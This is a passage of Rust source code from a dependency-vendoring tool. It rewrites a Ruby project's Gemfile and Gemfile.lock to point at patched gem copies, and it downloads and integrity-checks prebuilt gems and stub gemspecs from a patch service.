                false, // live-wired: never unwind the uuid dir on failure
                service,
                &mut warnings,
            )
            .await
            {
                Ok(materialised) => materialised,
                Err(outcome) => return rebuild_needs_every_prebuild(*outcome),
            };
            if !result.success {
                return done(result, None, warnings);
            }
            warnings.push(VendorWarning::new(
                "vendor_artifact_rebuilt",
                format!(
                    "the committed vendored copy for {name}@{version} was missing or \
                     stale; rebuilt at {copy_rel} (Gemfile and Gemfile.lock untouched)"
                ),
            ));
            // The rebuilt tree may differ from the one the ledger
            // inventoried (a service ↔ local flip swaps the stub gemspec):
            // hand back a refreshed entry. Its wiring is empty ON PURPOSE —
            // the caller's `carry_forward_wiring` (same uuid) re-attaches the
            // first run's records, the only copy of the pre-vendor originals.
            let file_inventory =
                inventory_or_warn(copy_dir, &format!("{name}@{version}"), &mut warnings).await;
            let entry = gem_entry(
                build_gem_purl(name, version),
                record,
                copy_rel.to_string(),
                built,
                file_inventory,
                Vec::new(),
            );
            return done(result, Some(entry), warnings);
        }
        // Dry runs fall through to the verify-only preview below.
    }

    if dry_run {
        // An unwired gem previews the Gemfile and lock edit refusals the wet
        // run raises (a declaration inside a `group` block, #1761), so a
        // takeover or eject preview over the restored text refuses too.
        if !lock_wired {
            if let Err(outcome) = gem_edits(purl, &prelude) {
                return *outcome;
            }
        }
        let previewed = match platforms.as_slice() {
            [] => super::service_fetch::preview_service(service, record, extract_gem_data).await,
            platforms => preview_platform_builds(service, record, name, platforms, builds).await,
        };
        if let Err(outcome) = previewed {
            return match lock_wired {
                true => rebuild_needs_every_prebuild(*outcome),
                false => *outcome,
            };
        }
        return done(
            super::common::preview_result(purl, copy_dir, &files_beside_stub(&record.files, name)),
            None,
            Vec::new(),
        );
    }

    // ── Gemfile + Gemfile.lock edits (pure, computed before any write) ────
    let (plan, lock_edit) = match gem_edits(purl, &prelude) {
        Ok(edits) => edits,
        Err(outcome) => return *outcome,
    };

    // ── materialise the patched copy ──────────────────────────────────────
    // Prefer the prebuilt `.gem` + stub gemspec from the patch service
    // (download + extract; no local install or patch-apply needed); else copy
    // the installed gem, drop in the local stub gemspec, and apply the patch.
    let mut warnings: Vec<VendorWarning> = Vec::new();
    if let Some(refusal) = service_offline_conflict(service) {
        return refusal;
    }
    let (mut result, built) = match materialise_patched_copy(
        purl,
        copy_dir,
        uuid_dir,
        name,
        platforms,
        builds,
        record,
        true, // fresh vendor: nothing pre-existing worth keeping
        service,
        &mut warnings,
    )
    .await
    {
        Ok(materialised) => materialised,
        Err(outcome) => return *outcome,
    };
    if !result.success {
        // The copy / stub / patch step left the result un-successful (and
        // cleaned up its own partial copy); neither project file was touched.
        return done(result, None, warnings);
    }
    result.package_path = copy_dir.display().to_string();

    // ── files of the copy git would not commit ───────────────────────────
    // Asked before either project file is written (see
    // `keep_copy_committable`). The inventory taken for it is the entry's,
    // below.
    let file_inventory =
        inventory_or_warn(copy_dir, &format!("{name}@{version}"), &mut warnings).await;
    if let Err(refusal) = keep_copy_committable(
        project_root,
        copy_rel,
        file_inventory.as_ref(),
        &mut warnings,
    )
    .await
    {
        let _ = remove_tree(uuid_dir).await;
        prune_empty_vendor_levels(uuid_dir).await;
        return refusal;
    }

    // ── Gemfile edit ─────────────────────────────────────────────────────
    // Both project files are user-owned: preserve their permission bits.
    let new_gemfile = apply_gemfile_plan(gemfile_text, &plan);
    if let Err(e) = atomic_write_bytes_preserving_mode(gemfile_path, new_gemfile.as_bytes()).await {
        let _ = remove_tree(uuid_dir).await;
        prune_empty_vendor_levels(uuid_dir).await;
        result.success = false;
        result.error = Some(format!("failed to write Gemfile: {e}"));
        return done(result, None, warnings);
    }

    // ── Gemfile.lock write (a failure here unwinds the Gemfile) ──────────
    let new_lock = lock_eol.restore(&lock_edit.text);
    if let Err(e) = atomic_write_bytes_preserving_mode(lock_path, new_lock.as_bytes()).await {
        let mut detail = format!("failed to write Gemfile.lock: {e}");
        // Unwind: a Gemfile pointing at a path the lock doesn't agree with
        // is exactly the half-wired state the pair edit exists to prevent —
        // restore the recorded original bytes.
        if let Err(e) =
            atomic_write_bytes_preserving_mode(gemfile_path, gemfile_text.as_bytes()).await
        {
            detail.push_str(&format!(" (Gemfile unwind also failed: {e})"));
        }
        let _ = remove_tree(uuid_dir).await;
        prune_empty_vendor_levels(uuid_dir).await;
        result.success = false;
        result.error = Some(detail);
        return done(result, None, warnings);
    }

    // ── marker + ledger entry ────────────────────────────────────────────
    let base_purl = build_gem_purl(name, version);
    let marker = VendorMarker::new("gem", &base_purl, record, vendored_at);
    write_marker_or_warn(uuid_dir, &marker, &mut warnings).await;

    let gemfile_record = match &plan {
        GemfilePlan::Rewrite {
            original_line,
            new_line,
            ..
        } => WiringRecord {
            file: GEMFILE.to_string(),
            kind: GEMFILE_WIRING_KIND.to_string(),
            action: WiringAction::Rewritten,
            key: Some(name.to_string()),
            original: Some(Value::String(original_line.clone())),
            new: Some(Value::String(new_line.clone())),
        },
        GemfilePlan::Append { block } => WiringRecord {
            file: GEMFILE.to_string(),
            kind: GEMFILE_WIRING_KIND.to_string(),
            action: WiringAction::Added,
            key: Some(name.to_string()),
            original: None,
            new: Some(Value::String(block.clone())),
        },
        // Re-vendor over our own wiring (see `GemfilePlan::RewireOurs`):
        // `original: None`, carried forward by the caller. The managed-fence
        // form stays `Added` with the whole updated block so revert deletes
        // the fence too.
        GemfilePlan::RewireOurs {
            new_line,
            managed_block,
            ..
        } => match managed_block {
            Some(block) => WiringRecord {
                file: GEMFILE.to_string(),
                kind: GEMFILE_WIRING_KIND.to_string(),
                action: WiringAction::Added,
                key: Some(name.to_string()),
                original: None,
                new: Some(Value::String(block.clone())),
            },
            None => WiringRecord {
                file: GEMFILE.to_string(),
                kind: GEMFILE_WIRING_KIND.to_string(),
                action: WiringAction::Rewritten,
                key: Some(name.to_string()),
                original: None,
                new: Some(Value::String(new_line.clone())),
            },
        },
    };
    // A rewire lifted OUR OWN previous PATH section, not pre-vendor
    // fragments: record `original: None` — the true originals live in the
    // ledger entry being replaced, which the caller carries forward by
    // wiring identity (`persist_vendor_entry`).
    let (original_lines, new_lines) = lock_record_lines(&lock_edit);
    let to_array =
        |lines: Vec<String>| Value::Array(lines.into_iter().map(Value::String).collect());
    let lock_record = WiringRecord {
        file: GEMFILE_LOCK.to_string(),
        kind: LOCK_WIRING_KIND.to_string(),
        action: WiringAction::Rewritten,
        key: Some(name.to_string()),
        original: (!lock_edit.rewired_ours).then(|| to_array(original_lines)),
        new: Some(to_array(new_lines)),
    };
    let mut wiring = vec![gemfile_record, lock_record];
    // The CHECKSUMS rewrite (when the lock had a registry entry for the gem)
    // rides in its OWN record: revert must restore the registry `sha256=`
    // line verbatim — it is not recomputable offline, and a bare entry on a
    // registry-sourced gem hard-fails frozen installs (spike, exit 16).
    // One line for the plain entry, one per rewritten platform entry for a
    // gem vendored as platform gems (see [`LOCK_CHECKSUM_WIRING_KIND`]).
    let checksum_lines = |lines: Vec<String>| match platforms.is_empty() {
        true => lines.into_iter().next().map(Value::String),
        false => Some(to_array(lines)),
    };
    let (originals, bares): (Vec<String>, Vec<String>) =
        lock_edit.checksum_rewrites.iter().cloned().unzip();
    if !bares.is_empty() {
        wiring.push(WiringRecord {
            file: GEMFILE_LOCK.to_string(),
            kind: LOCK_CHECKSUM_WIRING_KIND.to_string(),
            action: WiringAction::Rewritten,
            key: Some(name.to_string()),
            original: checksum_lines(originals),
            new: checksum_lines(bares),
        });
    } else if lock_edit.rewired_ours && !lock_edit.checksum_bare.is_empty() {
        // Re-vendor with the bare path-form line already in place (our
        // previous run stripped the registry token): the record must ride
        // again with `original: None` — dropped, the first run's registry
        // `sha256=` line would vanish from the ledger with the entry being
        // replaced, and a later --revert could no longer restore it (a bare
        // leftover on a registry gem hard-fails frozen installs, exit 16).
        wiring.push(WiringRecord {
            file: GEMFILE_LOCK.to_string(),
            kind: LOCK_CHECKSUM_WIRING_KIND.to_string(),
            action: WiringAction::Rewritten,
            key: Some(name.to_string()),
            original: None,
            new: checksum_lines(lock_edit.checksum_bare.clone()),
        });
    }

    // The whole tree, stub gemspec included: no lockfile integrity covers a
    // path source's bytes.
    let entry = gem_entry(
        base_purl,
        record,
        copy_rel.to_string(),
        built,
        file_inventory,
        wiring,
    );

    done(result, Some(entry), warnings)
}

/// The outcome of rebuilding a copy the lock is ALREADY wired to when the
/// service lists no prebuild for one of its platforms. For a gem that is
/// not vendored yet that is a skip
/// ([`super::VENDOR_PREBUILT_PLATFORM_PENDING`]): nothing depends on the
/// copy. Here the lock names a tree that is missing or damaged, and no
/// older patch stands in for it, so it is the plain miss, a failure.
fn rebuild_needs_every_prebuild(outcome: VendorOutcome) -> VendorOutcome {
    match outcome {
        VendorOutcome::Refused { code, detail }
            if code == super::VENDOR_PREBUILT_PLATFORM_PENDING =>
        {
            refused(super::VENDOR_PREBUILT_REQUIRED, detail)
        }
        other => other,
    }
}

/// The ledger entry for a vendored gem copy: `wiring` is the Gemfile + lock
/// records on a full vendor, empty on an artifact-only rebuild (see the hot
/// path). `builds` are the platform trees of a copy vendored as platform
/// gems, each with the patch it was built from (empty for the gem's own
/// tree).
fn gem_entry(
    base_purl: String,
    record: &PatchRecord,
    copy_rel: String,
    builds: Vec<GemBuildEntry>,
    file_inventory: Option<std::collections::BTreeMap<String, String>>,
    wiring: Vec<WiringRecord>,
) -> VendorEntry {
    VendorEntry {
        gem_builds: builds,
        ..VendorEntry::new(
            "gem".to_string(),
            base_purl,
            record.uuid.clone(),
            VendorArtifact {
                yarn_berry10c0: None,
                path: copy_rel,
                sha256: String::new(), // dir-shaped: whole-tree integrity is the inventory
                size: None,
                platform_locked: None,
                file_inventory,
            },
            wiring,
        )
    }
}

/// The path-source stub gemspec served as the gem's SECOND artifact, alongside
/// the `.gem` (mirrors npm's `yarn-berry-zip`). The converter generates it
/// because a `.gem` only carries the gemspec as YAML in `metadata.gz`, not the
/// eval-able Ruby form a bundler path source loads.
pub(crate) const GEM_STUB_ARTIFACT_KIND: &str = "gem-stub-gemspec";

/// Download and verify the `.gem` and its stub gemspec. Missing, invalid, or
/// native-extension stubs are refused.
async fn gem_service_archive(
    service: Option<&VendorServiceConfig>,
    record: &PatchRecord,
    name: &str,
) -> Result<(super::service_fetch::VerifiedArchive, Vec<u8>), Box<VendorOutcome>> {
    let cfg = service
        .filter(|cfg| cfg.service_enabled())
        .ok_or_else(|| Box::new(super::service_fetch::required()))?;
    // Step 1: the prebuilt `.gem` (sha512-verified against the reference).
    let fetched = fetch_verified_archive(cfg, &record.uuid).await;
    let subject = format!(".gem for {name}");
    let policy = ServicePolicy::Refused;
    let archive = policy.settle(fetched, ".gem", &subject)?;

    // Step 2: the stub gemspec the converter generated alongside the `.gem`.
    let stub = match fetch_verified_secondary(cfg, &archive, GEM_STUB_ARTIFACT_KIND).await {
        SecondaryArtifactResult::Ready(bytes) => bytes,
        SecondaryArtifactResult::Absent => {
            return Err(policy.miss(
                "the patch service served no stub gemspec for this gem (a native-extension \
                 gem, or a patch built before the stub rollout)"
                    .to_string(),
            ));
        }
        SecondaryArtifactResult::IntegrityMismatch(reason) => {
            return Err(policy.hard(
                "vendor_prebuilt_integrity_mismatch",
                format!(
                    "prebuilt stub gemspec for {name} failed integrity verification ({reason}); \
                     refusing to fall back to a local build on tampered bytes"
                ),
            ));
        }
        SecondaryArtifactResult::Failed(reason) => {
            return Err(policy.miss(format!("could not fetch the stub gemspec ({reason})")));
        }
    };
    refuse_unusable_stub(policy, name, name, &String::from_utf8_lossy(&stub))?;
    Ok((archive, stub))
}

/// [`gem_service_archive`], then atomically replace the copy with the
/// unpacked gem and its stub gemspec. A `.gitignore` the gem ships whose
/// rules hide a file of the copy, and a `.gitattributes` whose rules
/// convert one, is emptied in it ([`empty_shipped`]). `recorded` is the
/// ledger inventory of the copy being restored, for `repair`: each such
/// file it names is restored as it records it, so a copy an earlier
/// release vendored comes back as that release wrote it.
#[allow(clippy::too_many_arguments)]
pub(super) async fn gem_service_copy(
    service: Option<&VendorServiceConfig>,
    record: &PatchRecord,
    name: &str,
    copy_dir: &Path,
    uuid_dir: &Path,
    unwind_uuid_dir: bool,
    recorded: Option<&std::collections::BTreeMap<String, String>>,
    warnings: &mut Vec<VendorWarning>,
) -> Result<(), Box<VendorOutcome>> {
    let (mut archive, stub) = gem_service_archive(service, record, name).await?;
    let policy = ServicePolicy::Refused;

    // Extract the patched `.gem`'s data.tar.gz into a STAGE sibling, add the
    // stub as `<name>.gemspec` (a path source needs one: a `.gem` carries
    // its gemspec in metadata.gz, and a `<name>.gemspec` among its files is
    // whatever the gem's repository had), and swap it into the copy dir only
    // once fully verified — a failure then leaves any pre-existing (possibly
    // live-wired) copy untouched and no husk behind.
    let stage = stage_dir_for(copy_dir);
    // A tree the download plan already extracted from these bytes (see
    // `prestage`) is moved into the stage instead; otherwise — or should
    // the move fail — extract here, as always.
    if !claim_prestaged(&mut archive, &stage, copy_dir).await {
        let _ = remove_tree(&stage).await;
        if let Err(e) = tokio::fs::create_dir_all(&stage).await {
            cleanup_failed_stage(&stage, uuid_dir, unwind_uuid_dir).await;
            return Err(policy.hard(
                "vendor_prebuilt_write_failed",
                format!("cannot create {}: {e}", stage.display()),
            ));
        }
        let gem_bytes = std::mem::take(&mut archive.bytes);
        if let Err(e) = extract_on_blocking_pool(gem_bytes, &stage, extract_gem_data).await {
            cleanup_failed_stage(&stage, uuid_dir, unwind_uuid_dir).await;
            return Err(policy.hard(
                "vendor_prebuilt_extract_failed",
                format!("cannot extract the prebuilt .gem: {e}"),
            ));
        }
    }
    // Checked while the tree is the gem's own files: a gem may ship a
    // `<name>.gemspec` the patch names, which the stub then replaces (see
    // `files_beside_stub`).
    if !copy_matches_after_hashes(&stage, &record.files).await {
        cleanup_failed_stage(&stage, uuid_dir, unwind_uuid_dir).await;
        return Err(policy.miss(format!(
            "prebuilt .gem for {name} extracted to an unexpected layout \
                 (patched files absent at their recorded paths)"
        )));
    }
    if let Err(e) = tokio::fs::write(stage.join(format!("{name}.gemspec")), &stub).await {
        cleanup_failed_stage(&stage, uuid_dir, unwind_uuid_dir).await;
        return Err(policy.hard(
            "vendor_prebuilt_write_failed",
            format!("cannot write the stub gemspec into the vendored dir: {e}"),
        ));
    }
    let which = Shipped::Hiding { recorded };
    let mut emptied: [Vec<String>; 2] = Default::default();
    for (kind, emptied) in SHIPPED_FILES.into_iter().zip(&mut emptied) {
        *emptied = match empty_shipped(kind, &stage, &record.files, which).await {
            Ok(emptied) => emptied,
            Err(e) => {
                cleanup_failed_stage(&stage, uuid_dir, unwind_uuid_dir).await;
                return Err(policy.hard(
                    "vendor_prebuilt_write_failed",
                    format!(
                        "cannot empty a `{}` the patched gem for {name} ships: {e}",
                        kind.name()
                    ),
                ));
            }
        };
    }
    if let Err(e) = swap_stage_into_place(&stage, copy_dir).await {
        cleanup_failed_stage(&stage, uuid_dir, unwind_uuid_dir).await;
        return Err(policy.hard(
            "vendor_prebuilt_write_failed",
            format!("cannot move the extracted .gem into place: {e}"),
        ));
    }
    warnings.push(archive.downloaded_warning(name));
    for (kind, emptied) in SHIPPED_FILES.into_iter().zip(&emptied) {
        warnings.extend(kind.neutralized_warning(name, "gem ships its", "copy", emptied));
    }
    Ok(())
}

/// Why the stub gemspec the service served for `subject` (the gem `name`,
/// or one platform's prebuild of it) cannot be vendored, checked before
/// anything is written so an unusable stub leaves no partial artifact.
fn refuse_unusable_stub(
    policy: ServicePolicy<'_>,
    name: &str,
    subject: &str,
    stub_text: &str,
) -> Result<(), Box<VendorOutcome>> {
    // Defense in depth: the converter does not emit a stub for native gems, but
    // refuse one here too — bundler silently skips extension builds for path
    // sources, so a native gem would install and then fail at `require` time.
    if gemspec_declares_extensions(stub_text) {
        return Err(policy.hard(
            NATIVE_EXTENSIONS_UNSUPPORTED,
            format!(
                "the served stub gemspec for {subject} declares native extensions; bundler does \
                 not build extensions for path-sourced gems. {}",
                // The Gemfile plan passed before the service was asked, so
                // the declaration is one hosted mode can edit too.
                native_extensions_remedy(name, true)
            ),
        ));
    }

    // Bundler rejects path-source gemspecs without summary/authors.
    let missing_attrs = gemspec_missing_required_attrs(stub_text);
    if !missing_attrs.is_empty() {
        let licenses_note = if gemspec_assigns_attr(stub_text, &["licenses", "license"]) {
            ""
        } else {
            " (it also omits `licenses`, a rubygems warning)"
        };
        let reason = format!(
            "the served stub gemspec for {subject} is invalid: it does not assign the \
             rubygems-required attribute(s) {}{licenses_note}; bundler validates \
             path-source gemspecs, so vendoring it would make every later \
             `bundle install` fail",
            missing_attrs.join(", "),
        );
        return Err(policy.hard(
            "vendor_prebuilt_stub_invalid",
            format!(
                "{}. Retry after the patch service publishes a corrected artifact",
                reason
            ),
        ));
    }
    Ok(())
}

/// How many platforms' gems (a patched platform gem and its stub gemspec
/// each) are downloaded at once.
const PREBUILD_DOWNLOADS_AT_ONCE: usize = 4;

/// Download and verify the patched gem of each of `platforms` and its stub
/// gemspec, and unpack them into `stage`: `<stage>/<platform>/` holds the
/// platform gem's files and `<name>.gemspec` (see the module docs). Each
/// platform's gem is the `tarball` of that platform's own patch (`builds`),
/// and its stub that patch's [`GEM_STUB_ARTIFACT_KIND`]; `record` is the
/// patch the gem is vendored through: the fix's source patch, which every
/// one of them must have been built from, or the patch of one locked
/// platform, and then all of them must be of the fix that one is of (the
/// patch it was built from, or itself when it stands alone). The ruby gem
/// of the source patch is never downloaded (bundler would have to build
/// its extensions).
///
/// Whether every locked platform can be vendored is settled first, from
/// the package references alone: while one of `platforms` has no patch in
/// `builds`, or its patch is not served yet, is of another fix than
/// `record`'s, or serves no stub, nothing is downloaded and the gem is
/// skipped ([`super::VENDOR_PREBUILT_PLATFORM_PENDING`]). A later failure
/// leaves a partial `stage` for the caller to remove. Returns the run's
/// advisories (the download, and the ignore files that were emptied) and
/// what the ledger records of each tree.
async fn stage_platform_builds(
    cfg: &VendorServiceConfig,
    record: &PatchRecord,
    name: &str,
    platforms: &[String],
    builds: &[GemBuildPatch<'_>],
    stage: &Path,
    recorded: Option<&std::collections::BTreeMap<String, String>>,
) -> Result<(Vec<VendorWarning>, Vec<GemBuildEntry>), Box<VendorOutcome>> {
    use futures_util::StreamExt as _;
    let policy = ServicePolicy::Refused;
    // SECURITY: a platform names a directory under the stage, and the
    // ledger a restore reads them from is committed, tamper-able data.
    if let Some(platform) = platforms.iter().find(|p| !is_platform_dir_name(p)) {
        return Err(policy.hard(
            "unsafe_coordinates",
            format!("unsafe gem platform `{platform}` for `{name}`"),
        ));
    }
    let quoted = |platforms: &[&str]| {
        platforms
            .iter()
            .map(|platform| format!("`{platform}`"))
            .collect::<Vec<_>>()
            .join(", ")
    };
    // Not a failure: a platform's patch is published once it is built, so
    // this is as likely "not yet" as "never", and nothing was touched.
    let pending = |missing: Vec<(&str, String)>, ready: &[&str]| {
        let have = match ready {
            [] => "no locked platform has one".to_string(),
            [one] => format!("`{one}` has one"),
            ready => format!("{} have one", quoted(ready)),
        };
        let why: Vec<String> = missing
            .iter()
            .map(|(platform, why)| format!("`{platform}`: {why}"))
            .collect();
        Box::new(refused(
            super::VENDOR_PREBUILT_PLATFORM_PENDING,
            format!(
                "no patch of this fix is available for every platform gem of `{name}` that \
                 {GEMFILE_LOCK} locks ({}; {have}); bundler never builds a `path:` gem's \
                 extensions, so the patch is not vendored until every locked platform has a \
                 patched gem of the same fix",
                why.join("; ")
            ),
        ))
    };
    let Some(patches) = locked_builds(platforms, builds) else {
        let missing: Vec<(&str, String)> = platforms
            .iter()
            .filter(|platform| !builds.iter().any(|b| b.platform == *platform))
            .map(|platform| (platform.as_str(), "no patch on offer".to_string()))
            .collect();
        let ready: Vec<&str> = platforms
            .iter()
            .map(String::as_str)
            .filter(|platform| builds.iter().any(|b| b.platform == *platform))
            .collect();
        return Err(pending(missing, &ready));
    };

    // What the service says of each platform's patch, before any download:
    // asked together, a few at a time, and read in lock order.
    let references: Vec<ServiceArtifact<ServedArtifacts>> = futures_util::stream::iter(&patches)
        .map(|patch| fetch_served_artifacts(cfg, &patch.record.uuid))
        .buffered(PREBUILD_DOWNLOADS_AT_ONCE)
        .collect()
        .await;
    // The fix the trees must all be of. The gem is vendored through the
    // patch of the ruby gem, which every platform's patch names as the one
    // it was built from; where that patch is not available, through the
    // patch of one locked platform, and the fix is what that one names.
    let led_by = patches
        .iter()
        .position(|patch| patch.record.uuid == record.uuid);
    // The fix a platform's patch belongs to, as its reference says: the
    // patch it was built from, or itself. A platform's patch stands alone
    // when the fix has no patch of the ruby gem to be built from (a change
    // in the code only that platform's gem holds, as a `java` gem's jar).
    let fix_of =
        |patch: &GemBuildPatch<'_>, reference: &ServiceArtifact<ServedArtifacts>| match reference {
            ServiceArtifact::Ready(served) => Some(
                served
                    .rebuilt_from_uuid
                    .clone()
                    .filter(|source| !source.is_empty())
                    .unwrap_or_else(|| patch.record.uuid.clone()),
            ),
            _ => None,
        };
    // A lead whose own reference is not ready (its gem is still being
    // built, say) is that platform's problem alone: the fix is then the
    // patch the first ready platform says it was built from, and each
    // platform is judged by it. A patch that stands alone names no fix
    // the lead could be of.
    let fix: Option<String> = match led_by {
        None => Some(record.uuid.clone()),
        Some(lead) => fix_of(&patches[lead], &references[lead]).or_else(|| {
            references.iter().find_map(|reference| match reference {
                ServiceArtifact::Ready(served) => served
                    .rebuilt_from_uuid
                    .clone()
                    .filter(|source| !source.is_empty()),
                _ => None,
            })
        }),
    };
    let mut missing: Vec<(&str, String)> = Vec::new();
    let mut ready: Vec<&str> = Vec::new();
    for (patch, reference) in patches.iter().zip(references) {
        let named = fix_of(patch, &reference);
        let why = match reference {
            ServiceArtifact::Ready(served) if named == fix => (!served.has(GEM_STUB_ARTIFACT_KIND))
                .then(|| "its patch serves no stub gemspec".to_string()),
            ServiceArtifact::Ready(served) => Some(
                match served
                    .rebuilt_from_uuid
                    .as_deref()
                    .filter(|source| !source.is_empty())
                {
                    Some(source) => format!(
                        "its patch {} belongs to another fix (it was built from {source})",
                        patch.record.uuid
                    ),
                    None => format!(
                        "its patch {} was not built from this fix's patch",
                        patch.record.uuid
                    ),
                },
            ),
            ServiceArtifact::Pending => Some("its patched gem is still being built".to_string()),
            ServiceArtifact::Unavailable(reason) => {
                Some(format!("its patched gem is not available ({reason})"))
            }
            failed => {
                let subject = format!("platform gem for {name} ({})", patch.platform);
                policy.settle(failed, "platform gem", &subject)?;
                None
            }
        };
        match why {
            Some(why) => missing.push((patch.platform, why)),
            None => ready.push(patch.platform),
        }
    }
    if !missing.is_empty() {
        return Err(pending(missing, &ready));
    }

    // The gems, a few platforms at a time and taken in lock order.
    let mut downloads = std::pin::pin!(futures_util::stream::iter(&patches)
        .map(|patch| async move {
            let subject = format!("{name} ({})", patch.platform);
            let fetched = fetch_verified_archive(cfg, &patch.record.uuid).await;
            let archive = policy.settle(
                fetched,
                "platform gem",
                &format!("platform gem for {subject}"),
            )?;
            let stub = match fetch_verified_secondary(cfg, &archive, GEM_STUB_ARTIFACT_KIND).await {
                SecondaryArtifactResult::Ready(bytes) => bytes,
                SecondaryArtifactResult::Absent => {
                    return Err(policy.miss(format!(
                        "the patch service served no stub gemspec for {subject}"
                    )))
                }
                SecondaryArtifactResult::IntegrityMismatch(reason) => {
                    return Err(policy.hard(
                        "vendor_prebuilt_integrity_mismatch",
                        format!(
                            "prebuilt stub gemspec for {subject} failed integrity verification \
                             ({reason}); refusing to vendor tampered bytes"
                        ),
                    ))
                }
                SecondaryArtifactResult::Failed(reason) => {
                    return Err(policy.miss(format!(
                        "could not fetch the stub gemspec for {subject} ({reason})"
                    )))
                }
            };
            Ok::<_, Box<VendorOutcome>>((patch, subject, archive, stub))
        })
        .buffered(PREBUILD_DOWNLOADS_AT_ONCE));

    let mut emptied: [Vec<String>; 2] = Default::default();
    let mut built: Vec<GemBuildEntry> = Vec::with_capacity(patches.len());
    let mut source_url = String::new();
    while let Some(downloaded) = downloads.next().await {
        let (patch, subject, archive, stub) = downloaded?;
        let platform = patch.platform;
        refuse_unusable_stub(policy, name, &subject, &String::from_utf8_lossy(&stub))?;

        let tree = stage.join(platform);
        if let Err(e) = tokio::fs::create_dir_all(&tree).await {
            return Err(policy.hard(
                "vendor_prebuilt_write_failed",
                format!("cannot create {}: {e}", tree.display()),
            ));
        }
        if source_url.is_empty() {
            source_url.clone_from(&archive.source_url);
        }
        let gemspec_integrity = archive
            .secondary
            .iter()
            .find(|a| a.kind == GEM_STUB_ARTIFACT_KIND)
            .map(|a| a.integrity_sri.clone())
            .unwrap_or_default();
        let gem_integrity = archive.integrity_sri.clone();
        if let Err(e) = extract_on_blocking_pool(archive.bytes, &tree, extract_gem_data).await {
            return Err(policy.hard(
                "vendor_prebuilt_extract_failed",
                format!("cannot extract the patched platform gem for {subject}: {e}"),
            ));
        }
        // The gem passed the service's digest for this platform's patch
        // above (`fetch_verified_archive`), which is what vouches for a
        // tree that ships none of the patched files: only one it does ship
        // can contradict the patch. Checked while the tree is the gem's own
        // files, before the stub takes the place of a `<name>.gemspec` it
        // ships (see `files_beside_stub`).
        let verified = super::verify::TreeVoucher::VerifiedDownload;
        if super::verify::verify_platform_tree(&tree, &patch.record.files, verified)
            .await
            .is_err()
        {
            return Err(policy.miss(format!(
                "patched platform gem for {subject} does not carry its patch (a patched file \
                 it ships is not the patched one)"
            )));
        }
        // The stub is a file of the tree a shipped rule may name, so it is
        // written before those rules are read.
        if let Err(e) = tokio::fs::write(tree.join(format!("{name}.gemspec")), &stub).await {
            return Err(policy.hard(
                "vendor_prebuilt_write_failed",
                format!("cannot write the stub gemspec for {subject} into the vendored dir: {e}"),
            ));
        }
        // The ledger's inventory of this tree, when a copy is restored.
        let in_tree: Option<std::collections::BTreeMap<String, String>> = recorded.map(|all| {
            all.iter()
                .filter_map(|(file, hash)| {
                    let file = file.strip_prefix(platform)?.strip_prefix('/')?;
                    Some((file.to_string(), hash.clone()))
                })
                .collect()
        });
        for (kind, emptied) in SHIPPED_FILES.into_iter().zip(&mut emptied) {
            let which = match kind {
                ShippedFile::Gitignore => Shipped::Every,
                ShippedFile::Gitattributes => Shipped::Hiding {
                    recorded: in_tree.as_ref(),
                },
            };
            match empty_shipped(kind, &tree, &patch.record.files, which).await {
                Ok(files) => {
                    emptied.extend(files.into_iter().map(|file| format!("{platform}/{file}")));
                }
                Err(e) => {
                    return Err(policy.hard(
                        "vendor_prebuilt_write_failed",
                        format!(
                            "cannot empty a `{}` the patched platform gem for {subject} ships: \
                             {e}",
                            kind.name()
                        ),
                    ));
                }
            }
        }
        built.push(GemBuildEntry {
            platform: platform.to_string(),
            uuid: patch.record.uuid.clone(),
            gem_integrity,
            gemspec_integrity,
            record: Some(patch.record.clone()),
        });
    }

    let mut warnings = vec![downloaded_warning(
        format_args!("{name} as patched platform gems ({})", platforms.join(", ")),
        &source_url,
    )];
    for (kind, emptied) in SHIPPED_FILES.into_iter().zip(&emptied) {
        warnings.extend(kind.neutralized_warning(
            name,
            "platform gems ship their",
            "trees",
            emptied,
        ));
    }
    Ok((warnings, built))
}

/// The advisory of [`empty_shipped`] for `.gitignore` files: the vendored
/// copy differs from the patched gem in the ignore files named.
const GITIGNORE_NEUTRALIZED: &str = "vendor_gem_gitignore_neutralized";

/// The advisory of [`empty_shipped`] for `.gitattributes` files: the
/// vendored copy differs from the patched gem in the files named.
const GITATTRIBUTES_NEUTRALIZED: &str = "vendor_gem_gitattributes_neutralized";

/// Which of the `.gitignore` or `.gitattributes` files a patched gem ships
/// [`empty_shipped`] empties.
#[derive(Clone, Copy)]
enum Shipped<'a> {
    /// Every one: the trees of a gem vendored as platform gems.
    Every,
    /// Those whose rules act on a file of the tree: a `.gitignore` that
    /// hides one, a `.gitattributes` that converts one.
    /// A gem may ship a `.gitignore` as data (a template it copies into a
    /// new project), and one that hides nothing is kept byte for byte.
    /// `recorded`, an inventory of the tree when the ledger has one,
    /// decides for the files it names: one it holds empty is emptied and
    /// one it holds as shipped is kept, whatever the rules say.
    Hiding {
        recorded: Option<&'a std::collections::BTreeMap<String, String>>,
    },
}

/// Whether a rule of the `.gitignore` at `path` matches one of `files`
/// (paths relative to the directory that holds it), as git reads it: for
/// the files below it, with a later rule and a negation having the last
/// word, and with a file under an ignored directory ignored whatever a
/// negation says of the file itself (git does not look inside such a
/// directory). An unreadable file hides nothing.
fn hides_a_file(path: &Path, files: &[&str]) -> bool {
    let Some(dir) = path.parent() else {
        return false;
    };
    let mut builder = ignore::gitignore::GitignoreBuilder::new(dir);
    if builder.add(path).is_some() {
        return false;
    }
    let Ok(rules) = builder.build() else {
        return false;
    };
    files.iter().any(|file| {
        // Top-down, as git walks: the first ignored directory settles it.
        let file = Path::new(file);
        let mut dirs: Vec<&Path> = file
            .ancestors()
            .skip(1)
            .filter(|dir| !dir.as_os_str().is_empty())
            .collect();
        dirs.reverse();
        dirs.into_iter()
            .any(|dir| rules.matched(dir, true).is_ignore())
            || rules.matched(file, false).is_ignore()
    })
}

/// What git does to a file's bytes at commit or checkout under one
/// conversion attribute, as the lines of a `.gitattributes` leave it.
#[derive(Clone, Copy, PartialEq)]
enum AttrState {
    /// `attr`
    Set,
    /// `-attr`
    Unset,
    /// `!attr`: whatever was inherited is forgotten.
    Unspecified,
    /// `attr=value`
    Value,
}

/// The pattern and the attribute words of one `.gitattributes` line, as
/// git splits it: a pattern in double quotes has C-style escapes (octal
/// ones among them) and may hold blanks. `None` for a blank line, a
/// comment, a macro definition (`[attr]`, which git reads only at the top
/// of a repository) and a line git does not take: a negated pattern, or
/// an unfinished quote.
fn attributes_line(line: &str) -> Option<(String, &str)> {
    let line = line.trim_start_matches([' ', '\t']).trim_end_matches('\r');
    if line.is_empty() || line.starts_with('#') || line.starts_with("[attr]") {
        return None;
